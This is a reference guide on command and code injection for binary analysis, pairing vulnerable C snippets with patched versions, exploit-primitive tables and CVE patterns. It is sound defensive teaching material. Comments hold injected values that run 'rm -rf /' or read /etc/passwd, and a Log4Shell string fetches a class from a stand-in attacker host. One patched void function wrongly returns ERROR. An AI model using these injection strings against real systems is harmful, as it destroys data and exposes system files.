# Command & Code Injection

## Overview

Injection occurs when untrusted data is passed to an interpreter (OS shell,
SQL, eval, deserialization engine) as part of a command or query. In binary
analysis, the focus is on OS command injection and unsafe deserialization
rather than web-layer injection.

## CWE Identifiers

| CWE | Name | Notes |
|-----|------|-------|
| CWE-78 | Improper Neutralization of Special Elements in OS Command | system()/popen() injection |
| CWE-77 | Command Injection | Generic command injection |
| CWE-502 | Deserialization of Untrusted Data | pickle, Java serialization, etc. |
| CWE-94 | Improper Control of Code Generation | eval() / code injection |
| CWE-917 | Improper Neutralization in Expression Language | Template injection |

## Binary-Level Indicators

```c
// OS command injection via system()
snprintf(cmd, sizeof(cmd), "ping -c 1 %s", user_host);
system(cmd);  // user_host = "127.0.0.1; rm -rf /" → command injection

// OS command injection via popen()
sprintf(cmd, "nslookup %s", domain);
popen(cmd, "r");  // same issue

// Exec with unsanitized arguments
execlp("sh", "sh", "-c", user_command, NULL);

// Unsafe deserialization
// Binary reads a serialized object from file/network
// and deserializes without type restriction
object = deserialize(untrusted_data);
object->execute();  // attacker controls the object type and methods

// Environment variable injection
char *path = getenv("CONFIG_PATH");
snprintf(cmd, sizeof(cmd), "cat %s", path);
system(cmd);
```

## Patch Patterns

```c
// FIX 1: Use execve() instead of system()
// Avoids shell interpretation entirely
char *args[] = {"ping", "-c", "1", user_host, NULL};
execve("/bin/ping", args, envp);

// FIX 2: Input validation/sanitization
if (!is_valid_hostname(user_host)) return ERROR;

// FIX 3: Removed shell invocation
// Replaced system("rm file") with unlink("file")

// FIX 4: Allowlist for deserialization types
if (!allowed_type(obj_type)) return ERROR;

// FIX 5: Shell-escape special characters
escape_shell_arg(user_host, escaped, sizeof(escaped));
```

## Cross-Function Analysis

- **Data flow to shell**: Trace user input from entry point (network read,
  file parse) to system()/popen()/exec*() calls.
- **Indirect injection**: User input stored in config/database, later read
  and used in command construction in a different function.
- **Environment manipulation**: Attacker controls environment variables that
  are later used in command strings or PATH lookups.
- **Multi-step construction**: Command string built across multiple functions —
  `format_cmd()` → `validate_cmd()` → `execute_cmd()`. Each function may
  assume another handles sanitization.
- **Return value trust**: Function returns a "sanitized" string that's actually
  not sanitized — caller passes it to system() assuming it's safe.

## Exploit Primitives

| Pattern | Primitive | Impact |
|---------|-----------|--------|
| system() with user input | Arbitrary command execution | Full system compromise |
| popen() with user input | Command execution + output read | Data exfiltration |
| Unsafe deserialization | Object instantiation control | Code execution |
| PATH manipulation | Binary substitution | Privilege escalation |
| Argument injection | Extra flags to command | Config override, file read |
| LD_PRELOAD injection | Shared library override | Code execution |
| IFS manipulation | Shell word splitting exploit | Command injection |

## Examples

### Command injection via string concatenation
```c
// VULN: user-controlled hostname in command string
void check_host(const char *host) {
    char cmd[512];
    snprintf(cmd, sizeof(cmd), "ping -c 1 %s", host);
    system(cmd);  // host = "8.8.8.8; cat /etc/passwd" → injection
}

// PATCHED: use execve to avoid shell interpretation
void check_host(const char *host) {
    char *args[] = {"/bin/ping", "-c", "1", (char *)host, NULL};
    execve("/bin/ping", args, environ);
}
```

### Indirect injection via config
```c
// VULN: path from config file used in system() call
void process_file(config_t *cfg) {
    char cmd[1024];
    snprintf(cmd, sizeof(cmd), "convert %s output.png", cfg->input_path);
    system(cmd);  // if config is writable, input_path can contain shell metacharacters
}

// PATCHED: validate input and use execve
void process_file(config_t *cfg) {
    if (!is_valid_path(cfg->input_path)) return ERROR;
    char *args[] = {"convert", cfg->input_path, "output.png", NULL};
    execve("/usr/bin/convert", args, environ);
}
```

## Real-World CVE Patterns

- **CVE-2021-44228** (Log4Shell): JNDI injection in Java logging — user-controlled
  log message triggers remote class loading via `${jndi:ldap://attacker/}`.
- **CVE-2014-6271** (Shellshock): environment variable injection in Bash — specially
  crafted environment variable definitions executed as commands.
- **CVE-2019-11043** (PHP-FPM): path_info manipulation leading to arbitrary code
  execution via crafted URL.

Pattern: Most injection CVEs involve user data flowing to an interpreter
(shell, SQL, LDAP) without proper escaping, often through multi-function
data flow paths where sanitization responsibilities are unclear.
